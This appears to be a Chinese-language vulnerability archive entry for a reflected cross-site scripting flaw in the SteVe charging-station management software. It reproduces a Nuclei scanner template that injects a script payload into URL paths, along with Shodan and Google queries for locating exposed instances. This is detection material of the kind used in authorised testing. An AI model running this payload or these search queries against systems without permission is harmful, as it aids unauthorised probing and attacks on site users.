---
title: 'steve-xss: SteVe - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: steve-community
product: Steve
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/steve-xss.yaml
biupoc_url: https://poc.biu.life/ti/TUfRrmF4VppYpO2EO41K26Gh8WoiRM1K3dYSMOI_zECrgsiVjT07JE1LfpI6aPlgmwuZAlaqRy226UcS4DxG
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/steve-xss.yaml
- https://github.com/clem9669/nuclei-templates/blob/Steve/vulnerabilities/other/steve-xss.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.2.6
- https://www.scribd.com/document/750003702/nykaa
- https://memoryleaks.ir/my-first-thousand/
- https://github.com/WadQamar10/Templates/blob/main/steve-xss.yaml
---

# steve-xss: SteVe - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TUfRrmF4VppYpO2EO41K26Gh8WoiRM1K3dYSMOI_zECrgsiVjT07JE1LfpI6aPlgmwuZAlaqRy226UcS4DxG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Steve
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SteVe contains a cross-site scripting vulnerability. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: steve-xss

info:
  name: SteVe - Cross-Site Scripting
  author: clem9669
  severity: medium
  description: |
    SteVe contains a cross-site scripting vulnerability. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://github.com/steve-community/steve
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
    cpe: cpe:2.3:a:steve-community:steve:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.title:"SteVe - Steckdosenverwaltung"
    google-query: intitle:"SteVe - Steckdosenverwaltung"
    product: steve
    vendor: steve-community
  tags: steve,xss,oss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/steve/services/"%3E%3Cscript%3Ealert(document.domain)%3C/script%3E/services/'
      - '{{BaseURL}}/services/"%3E%3Cscript%3Ealert(document.domain)%3C/script%3E/services/'

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<script>alert(document.domain)</script>/services/?stylesheet=1">'

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100eb01a4ebb16d2f2aca4cea9d06b3633dbb79e64b7e699421b906e2062f7697c402202a1a85da52c8f1698fa13a8ccb19507bd8ae94e7dacb42bc5f545220783d0f23:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_steve-xss-steve-cross-site-scripting.yaml`](../../pocs/2025/2025_steve-xss-steve-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/steve-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/steve-xss.yaml
- https://github.com/clem9669/nuclei-templates/blob/Steve/vulnerabilities/other/steve-xss.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.2.6
- https://www.scribd.com/document/750003702/nykaa
- https://memoryleaks.ir/my-first-thousand/
- https://github.com/WadQamar10/Templates/blob/main/steve-xss.yaml
